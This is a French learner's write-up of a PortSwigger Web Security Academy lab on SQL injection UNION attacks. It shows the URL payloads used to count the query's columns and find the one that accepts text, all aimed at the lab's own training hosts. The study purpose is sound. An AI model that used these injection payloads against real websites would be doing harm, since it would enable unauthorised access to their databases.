---
type: writeup
plateforme: PortSwigger
sujet: "[[SQL injection]]"
niveau: apprentice
difficulte: apprentice
statut: termine
aide: seul
date: 2026-10-17
tags:
  - type/writeup
  - portswigger
---
# finding a column containing text

> [!question] Objectif du lab
> This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. To construct such an attack, you first need to determine the number of columns returned by the query. You can do this using a technique you learned in a previous lab. The next step is to identify a column that is compatible with string data.
> 
> The lab will provide a random value that you need to make appear within the query results. To solve the lab, perform a SQL injection UNION attack that returns an additional row containing the value provided. This technique helps you determine which columns are compatible with string data.

## 1. Analyse
- **Fonctionnalité ciblée** : Parametre de l'url lors du filtragede catégories
- **Point d'entrée / paramètre** : Le parametre filter
- **Hypothèse** : On va trouver le type d'une colonne string 

## 2. Démarche
Premièrement il faut déterminer lenombre de colonnes, je test avec 3
```http
https://0ac40067040f2a7e81c5ac82004200bd.web-security-academy.net/filter?category=Accessories%27%20UNION%20SELECT%20Null,%20Null,%20Null%20--
```
Bingo ça marche

Maintenant il faut déterminer quel colonne est de type string
```http
https://0ac40067040f2a7e81c5ac82004200bd.web-security-academy.net/filter?category=Accessories%27%20UNION%20SELECT 'a' ,%20Null,%20Null%20--
```
ça marche bien, on retourne une erreur 500, internal servor error. 
On continue : 
```http
https://0aee003b047a32fd82862fbd008700ba.web-security-academy.net/filter?category=Accessories%27UNION%20SELECT%20Null,%27a%27,%20Null%20--
```
Cette fois ça marche on sais donc que c'est la deuxième colonne qui est de type string. 

Dans le lab on nous donne une chaine a faire ressortir on essaie avec et ça marche : 
```http
https://0aee003b047a32fd82862fbd008700ba.web-security-academy.net/filter?category=Accessories%27UNION%20SELECT%20Null,%271psCKp%27,%20Null%20--
```
Lab Solved
## 3. Payload / exploit final
On trouve le nombre de table
```
https://0ac40067040f2a7e81c5ac82004200bd.web-security-academy.net/filter?category=Accessories%27%20UNION%20SELECT%20Null,%20Null,%20Null%20--

```

On cherche la colonne qui est de type string on trouve que c'est la 2ème : 
```http
https://0aee003b047a32fd82862fbd008700ba.web-security-academy.net/filter?category=Accessories%27UNION%20SELECT%20Null,%27a%27,%20Null%20--
```
## 4. Pourquoi ça marche
<!-- l'explication côté serveur, avec tes mots -->
ça marche car les entrer utilisateur sont directement ajouter à la requête SQL de base, nous combinons l'union attaque pour retrouverf lenombre dfe colonne et ensuite le type de données qu'on cherche. 

## 5. Ce que j'ai appris
- Mise en pratique de la tecxhnique pour retrouver le type de données 
- 
- [x] Note [[SQL injection]] enrichie (variante, payload, détection) ✅ 2026-10-17
- [ ] 1-2 flashcards ajoutées

> [!info] Propriété `aide` : `seul` · `indice` · `solution` — sois honnête, les labs non faits seul reviennent dans « À refaire » sur [[PortSwigger]].

## Flashcards
#flashcards/web

